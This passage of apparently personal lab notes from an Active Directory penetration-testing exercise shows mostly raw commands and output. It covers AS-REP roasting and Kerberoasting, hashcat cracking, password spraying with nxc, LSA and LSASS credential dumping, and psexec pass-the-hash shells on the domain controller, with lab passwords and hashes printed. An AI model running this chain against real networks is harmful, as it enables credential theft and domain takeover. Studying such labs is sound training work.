$krb5asrep$23$mike@CORP.COM:782e3801f254b871e23ccf5fafad7486$0fb11a2051d451b4aa2a2010371bdd8c0e718af620f933cb0be6410c1f7c13573b91051061185e6308b9f323d8a1059079a1854c57c91758eb584eaaa575c4a87ef07ae048e3baf1e9041132b082578477c1b9ca15e5d201b2fe32fb40235775891233bdf0e51de7e50023ab3f4f2321bbd7629cb094f3727789f80df56bf27c987b0abef6fbf4c18199f02bef49643946d6b330732ef4876d59367eac0aa6301841577f16908944f70fd6e311784eade36694292191e303061350e56b21c477b7e749574ec21d330dba63b6c06b7ca2753a963930ffa0246b3bfb4f4415f26006cf14bd
$krb5asrep$23$dave@CORP.COM:b205a4c90b9d309ef88babd832f50b15$f3e365adfccff2d0cc360fa3cb5e9c1f73d0016dcdb51894d8ca884a4e6811913b0d646166045f7ecf0b8941ab2ced82a543becb88d128c378975a776ab0f2ec9f2343224e60f947fe9b211dc056aef85bdf44e5e7e759c013777e303cf99242278feda810947bbaa52cad9f837b88389a1900b02bab8b03f9553fe029d28aa31280e33a4a86444fbbeffc10d7dc77faf623377046fab5d8e5590acfd032ed426c404a60dfc7ffac61a38e21c90dcf832d97fe5715642bcc0f3662776cb832286c7202c50ecb1fc99b319ec6c85fb16825ac4fc9daf388ccfb542f8ecd3bf562109dba1c
```
```bash!
┌──(kali㉿kali)-[~/Desktop]
└─$ sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r ./1.rule --force

[sudo] password for kali: 
hashcat (v6.2.6) starting

You have enabled --force to bypass dangerous warnings and errors!
This can hide serious problems and should only be done when debugging.
Do not report hashcat issues encountered when using --force.

..............

$krb5asrep$23$mike@CORP.COM:3e5a90e18989e631bdac9a4fabd135d1$952bcaf91f10fc7dfdce41c29dff4765b7f47f29d6c0ab188960502d25f7effe439fdc853f60efeaa67aed511ce4b7b7c8fbc73f12d26dc584166fb45d365038141f863fa8a7d4d34b0a7b193baa1550083b9eb98a8c1e6c896c0140b399e9b4edf79af6e9ba86d249ad7c0d103f7fd91d13727a0ce9ac9cd5b909bc02bfffff08ff2155aa3e90212771f19f0bf3b793d5d72250b4166f60816b89832cb5b523a2fc887ee51c99198cea86c41264ba38e49a4720ee67e6d5d2ac7e3b8aa79672aafaa7d6b053c84f7425ced184a50d9ac32533da558e47f949d84f52f5431c25a0d56e31:Darkness1099!
Approaching final keyspace - workload adjusted.           

                                                          
Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: hashes.asreproast

...................
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb 192.168.131.0/24 -u mike -p 'Darkness1099!'
SMB         192.168.131.72  445    WEB04            [*] Windows Server 2022 Build 20348 x64 (name:WEB04) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                          
SMB         192.168.131.74  445    CLIENT74         [*] Windows 11 Build 22000 x64 (name:CLIENT74) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
SMB         192.168.131.73  445    FILES04          [*] Windows Server 2022 Build 20348 x64 (name:FILES04) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                        
SMB         192.168.131.75  445    CLIENT75         [*] Windows 11 Build 22000 x64 (name:CLIENT75) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
SMB         192.168.131.70  445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:corp.com) (signing:True) (SMBv1:False)                                                                                                             
SMB         192.168.131.72  445    WEB04            [+] corp.com\mike:Darkness1099! 
SMB         192.168.131.74  445    CLIENT74         [+] corp.com\mike:Darkness1099! 
SMB         192.168.131.73  445    FILES04          [+] corp.com\mike:Darkness1099! 
SMB         192.168.131.75  445    CLIENT75         [+] corp.com\mike:Darkness1099! (Pwn3d!)
SMB         192.168.131.70  445    DC1              [+] corp.com\mike:Darkness1099!
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb 192.168.131.75 -u mike -p 'Darkness1099!' --lsa
SMB         192.168.131.75  445    CLIENT75         [*] Windows 11 Build 22000 x64 (name:CLIENT75) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
SMB         192.168.131.75  445    CLIENT75         [+] corp.com\mike:Darkness1099! (Pwn3d!)
SMB         192.168.131.75  445    CLIENT75         [+] Dumping LSA secrets

..............

SMB         192.168.131.75  445    CLIENT75         NL$KM:cda4fcaf3907e8ef7f0c19260d38dbc10176b1388699e96084671408a740c1fe3ba2d5b802a4bc17e929d980870967ad0524d1e9691c9670b8a1e95dde293cdb                                                                        
SMB         192.168.131.75  445    CLIENT75         CORP\maria:passwordt_1415
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb 192.168.131.75 -u mike -p 'Darkness1099!' -M nanodump
[*] Ignore OPSEC in configuration is set and OPSEC unsafe module loaded
SMB         192.168.131.75  445    CLIENT75         [*] Windows 11 Build 22000 x64 (name:CLIENT75) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
SMB         192.168.131.75  445    CLIENT75         [+] corp.com\mike:Darkness1099! (Pwn3d!)

..............

NANODUMP    192.168.131.75  445    CLIENT75         CORP\mike:47e32393c9e3c9a53e80386f951f21ba
NANODUMP    192.168.131.75  445    CLIENT75         CORP\mike:47e32393c9e3c9a53e80386f951f21ba
NANODUMP    192.168.131.75  445    CLIENT75         CORP\maria:2a944a58d4ffa77137b2c587e6ed7626
NANODUMP    192.168.131.75  445    CLIENT75         CLIENT75\offsec:2892d26cdf84d7a70e2eb3b9f05c425e
NANODUMP    192.168.131.75  445    CLIENT75         CORP\dave:08d7a47a6f9f66b97b1bae4178747494
NANODUMP    192.168.131.75  445    CLIENT75         CORP.COM\dave:Flowers1

```
```powershell
mimikatz # sekurlsa::logonpasswords

...........

Authentication Id : 0 ; 1877203 (00000000:001ca4d3)
Session           : Service from 0
User Name         : maria
Domain            : CORP
Logon Server      : DC1
Logon Time        : 4/4/2026 1:56:17 PM
SID               : S-1-5-21-1987370270-658905905-1781884369-22102
        msv :
         [00000003] Primary
         * Username : maria
         * Domain   : CORP
         * NTLM     : 2a944a58d4ffa77137b2c587e6ed7626
         * SHA1     : 334214b2b9e5e6059269ca4e9cb5b16cf779dc07
         * DPAPI    : 49e3867770762547715227fab20efcc6
        tspkg :
        wdigest :
         * Username : maria
         * Domain   : CORP
         * Password : (null)
        kerberos :
         * Username : maria
         * Domain   : CORP.COM
         * Password : (null)
        ssp :
        credman :
        cloudap :       KO
```
```powershell
PS C:\Users\mike> net user maria /domain
The request will be processed at a domain controller for domain corp.com.

User name                    maria

..........

Local Group Memberships
Global Group memberships     *Domain Users         *Domain Admins
The command completed successfully.
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-psexec maria:'passwordt_1415'@192.168.131.70                         
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on 192.168.131.70.....
[*] Found writable share ADMIN$
[*] Uploading file JXzmVEqd.exe
[*] Opening SVCManager on 192.168.131.70.....
[*] Creating service Ilqn on 192.168.131.70.....
[*] Starting service Ilqn.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.20348.887]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-psexec -hashes :2a944a58d4ffa77137b2c587e6ed7626 maria@192.168.131.70
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on 192.168.131.70.....
[*] Found writable share ADMIN$
[*] Uploading file OjEclJqU.exe
[*] Opening SVCManager on 192.168.131.70.....
[*] Creating service QIjO on 192.168.131.70.....
[*] Starting service QIjO.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.20348.887]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```
### VM Group 3
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ nxc smb 192.168.131.0/24 -u meg -p 'VimForPowerShell123!' 
SMB         192.168.131.74  445    CLIENT74         [*] Windows 11 Build 22000 x64 (name:CLIENT74) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
SMB         192.168.131.72  445    WEB04            [*] Windows Server 2022 Build 20348 x64 (name:WEB04) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                          
SMB         192.168.131.73  445    FILES04          [*] Windows Server 2022 Build 20348 x64 (name:FILES04) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                        
SMB         192.168.131.75  445    CLIENT75         [*] Windows 11 Build 22000 x64 (name:CLIENT75) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
SMB         192.168.131.70  445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:corp.com) (signing:True) (SMBv1:False)                                                                                                             
SMB         192.168.131.74  445    CLIENT74         [+] corp.com\meg:VimForPowerShell123! 
SMB         192.168.131.72  445    WEB04            [+] corp.com\meg:VimForPowerShell123! 
SMB         192.168.131.73  445    FILES04          [+] corp.com\meg:VimForPowerShell123! 
SMB         192.168.131.75  445    CLIENT75         [+] corp.com\meg:VimForPowerShell123! 
SMB         192.168.131.70  445    DC1              [+] corp.com\meg:VimForPowerShell123! 
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```
- AS-REP Roasting

    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ impacket-GetNPUsers -dc-ip 192.168.131.70 -request -outputfile hashes.asreproast corp.com/meg:'VimForPowerShell123!'
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    Name  MemberOf                                  PasswordLastSet             LastLogon                   UAC      
    ----  ----------------------------------------  --------------------------  --------------------------  --------
    dave  CN=Development Department,DC=corp,DC=com  2022-09-07 12:54:57.521205  2026-04-05 05:11:28.426782  0x410200 



    /usr/share/doc/python3-impacket/examples/GetNPUsers.py:165: DeprecationWarning: datetime.datetime.utcnow() is deprecated and scheduled for removal in a future version. Use timezone-aware objects to represent datetimes in UTC: datetime.datetime.now(datetime.UTC).
      now = datetime.datetime.utcnow() + datetime.timedelta(days=1)
    $krb5asrep$23$dave@CORP.COM:0b0917e7a4227d7f202f55d20861c419$0a5dd89501b4e4afe3c177d68fcec9390149123ad4d0769b910789ef85b0da63c0abbb9dd4d80a8da4794dff9cc49baf77425755deb62075131b55ea3377d550d9a065792daf847e1d7b43d3f3709916b4f8f1186e334787ba38044d78a54ff9eff52fbb839f9fe8abf54e02b45e3abbede239b812a5622bc4fe4b07ead4fd3b117fec6df6ed8f98be598b3a48f046e7f88ee6700db19fc48af9735ae17bf7c20a45b413e937f354722999a210938b813d1f692738ad528fcef752504959c8da32460949b3cab9dc055352f56345e55a57ca32b0ac9f67635cf2acc0d100b2fe8dbf5a92
    ```
    ```bash!
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r ./1.rule --force
    [sudo] password for kali: 
    hashcat (v6.2.6) starting

    You have enabled --force to bypass dangerous warnings and errors!
    This can hide serious problems and should only be done when debugging.
    Do not report hashcat issues encountered when using --force.

    .............

    $krb5asrep$23$dave@CORP.COM:0b0917e7a4227d7f202f55d20861c419$0a5dd89501b4e4afe3c177d68fcec9390149123ad4d0769b910789ef85b0da63c0abbb9dd4d80a8da4794dff9cc49baf77425755deb62075131b55ea3377d550d9a065792daf847e1d7b43d3f3709916b4f8f1186e334787ba38044d78a54ff9eff52fbb839f9fe8abf54e02b45e3abbede239b812a5622bc4fe4b07ead4fd3b117fec6df6ed8f98be598b3a48f046e7f88ee6700db19fc48af9735ae17bf7c20a45b413e937f354722999a210938b813d1f692738ad528fcef752504959c8da32460949b3cab9dc055352f56345e55a57ca32b0ac9f67635cf2acc0d100b2fe8dbf5a92:Flowers1

    Session..........: hashcat
    Status...........: Cracked
    Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
    Hash.Target......: $krb5asrep$23$dave@CORP.COM:0b0917e7a4227d7f202f55d...bf5a92

    ..............
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ nxc smb 192.168.131.0/24 -u user.txt -p passwd.txt --continue-on-success
    SMB         192.168.131.70  445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:corp.com) (signing:True) (SMBv1:False)                                                                                                             
    SMB         192.168.131.72  445    WEB04            [*] Windows Server 2022 Build 20348 x64 (name:WEB04) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                          
    SMB         192.168.131.73  445    FILES04          [*] Windows Server 2022 Build 20348 x64 (name:FILES04) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                        
    SMB         192.168.131.74  445    CLIENT74         [*] Windows 11 Build 22000 x64 (name:CLIENT74) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
    SMB         192.168.131.75  445    CLIENT75         [*] Windows 11 Build 22000 x64 (name:CLIENT75) (domain:corp.com) (signing:False) (SMBv1:False)
    .........
    SMB         192.168.131.74  445    CLIENT74         [+] corp.com\dave:Flowers1 (Pwn3d!)
    SMB         192.168.131.74  445    CLIENT74         [-] corp.com\backupuser:Flowers1 STATUS_ACCOUNT_LOCKED_OUT 
    SMB         192.168.131.75  445    CLIENT75         [+] corp.com\meg:VimForPowerShell123! 
    SMB         192.168.131.75  445    CLIENT75         [-] corp.com\dave:VimForPowerShell123! STATUS_LOGON_FAILURE 
    SMB         192.168.131.75  445    CLIENT75         [-] Connection Error: Error occurs while reading from remote(104)
    SMB         192.168.131.75  445    CLIENT75         [+] corp.com\dave:Flowers1 (Pwn3d!)
    .........
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ nxc smb 192.168.131.74 -u dave -p Flowers1 --lsa                    
    SMB         192.168.131.74  445    CLIENT74         [*] Windows 11 Build 22000 x64 (name:CLIENT74) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
    SMB         192.168.131.74  445    CLIENT74         [+] corp.com\dave:Flowers1 (Pwn3d!)
    SMB         192.168.131.74  445    CLIENT74         [+] Dumping LSA secrets
    ...........
    SMB         192.168.131.74  445    CLIENT74         corp\jeffadmin:BrouhahaTungPerorateBroom2023!
    SMB         192.168.131.74  445    CLIENT74         [+] Dumped 15 LSA secrets to /home/kali/.nxc/logs/CLIENT74_192.168.131.74_2026-04-05_052232.secrets and /home/kali/.nxc/logs/CLIENT74_192.168.131.74_2026-04-05_052232.cached
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ vim user.txt  

    ┌──(kali㉿kali)-[~/Desktop]
    └─$ vim passwd.txt 

    ┌──(kali㉿kali)-[~/Desktop]
    └─$ nxc smb 192.168.131.0/24 -u user.txt -p passwd.txt --continue-on-success
    SMB         192.168.131.72  445    WEB04            [*] Windows Server 2022 Build 20348 x64 (name:WEB04) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                          
    SMB         192.168.131.74  445    CLIENT74         [*] Windows 11 Build 22000 x64 (name:CLIENT74) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
    SMB         192.168.131.70  445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:corp.com) (signing:True) (SMBv1:False)                                                                                                             
    SMB         192.168.131.75  445    CLIENT75         [*] Windows 11 Build 22000 x64 (name:CLIENT75) (domain:corp.com) (signing:False) (SMBv1:False)                                                                                                                
    SMB         192.168.131.73  445    FILES04          [*] Windows Server 2022 Build 20348 x64 (name:FILES04) (domain:corp.com) (signing:False) (SMBv1:False)
    ...........
    SMB         192.168.131.70  445    DC1              [+] corp.com\jeffadmin:BrouhahaTungPerorateBroom2023! (Pwn3d!)
    ..........
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ impacket-psexec jeffadmin:'BrouhahaTungPerorateBroom2023!'@192.168.131.70             
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    [*] Requesting shares on 192.168.131.70.....
    [*] Found writable share ADMIN$
    [*] Uploading file DkGMmfge.exe
    [*] Opening SVCManager on 192.168.131.70.....
    [*] Creating service AVNa on 192.168.131.70.....
    [*] Starting service AVNa.....
    [!] Press help for extra shell commands
    Microsoft Windows [Version 10.0.20348.887]
    (c) Microsoft Corporation. All rights reserved.

    C:\Windows\system32>
    ```

- Kerberoasting

    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ impacket-GetUserSPNs -dc-ip 192.168.131.70 -request -outputfile hashes.kerberoast corp.com/pete:'Nexus123!'
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    ServicePrincipalName    Name         MemberOf                                  PasswordLastSet             LastLogon                   Delegation    
    ----------------------  -----------  ----------------------------------------  --------------------------  --------------------------  -------------
    HTTP/web04.corp.com     iis_service                                            2022-09-07 08:38:43.411468  2023-03-01 06:40:02.088156  unconstrained 
    HTTP/web04              iis_service                                            2022-09-07 08:38:43.411468  2023-03-01 06:40:02.088156  unconstrained 
    HTTP/web04.corp.com:80  iis_service                                            2022-09-07 08:38:43.411468  2023-03-01 06:40:02.088156  unconstrained 
    http/files04.corp.com   backupuser   CN=Domain Admins,CN=Users,DC=corp,DC=com  2026-04-05 05:07:08.473652  <never>                                   



    [-] CCache file is not found. Skipping...
    ```

    > [!info]
    > backupuser 是 Domain Admins
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ sudo hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r ./1.rule --force

    [sudo] password for kali: 
    hashcat (v6.2.6) starting

    You have enabled --force to bypass dangerous warnings and errors!
    This can hide serious problems and should only be done when debugging.
    Do not report hashcat issues encountered when using --force.
    ..........
    $krb5tgs$23$*iis_service..........:Strawberry1
    ..........
    $krb5tgs$23$*backupuser..........:DonovanJadeKnight1
    ..........
    ```
    ```bash
    ┌──(kali㉿kali)-[~/Desktop]
    └─$ impacket-psexec backupuser:DonovanJadeKnight1@192.168.131.70
    Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

    [*] Requesting shares on 192.168.131.70.....
    [*] Found writable share ADMIN$
    [*] Uploading file iHIiiVIF.exe
    [*] Opening SVCManager on 192.168.131.70.....
    [*] Creating service oYuD on 192.168.131.70.....
    [*] Starting service oYuD.....
    [!] Press help for extra shell commands
    Microsoft Windows [Version 10.0.20348.887]
    (c) Microsoft Corporation. All rights reserved.

    C:\Windows\system32> 
    ```

---

## 🔗 資料來源 (References)
- [HackMD 原始筆記 - Windows Active Directory 驗證](https://hackmd.io/@5JVAxiEFSz-M2n3hGZoxgQ/rJjT0sDiZg)
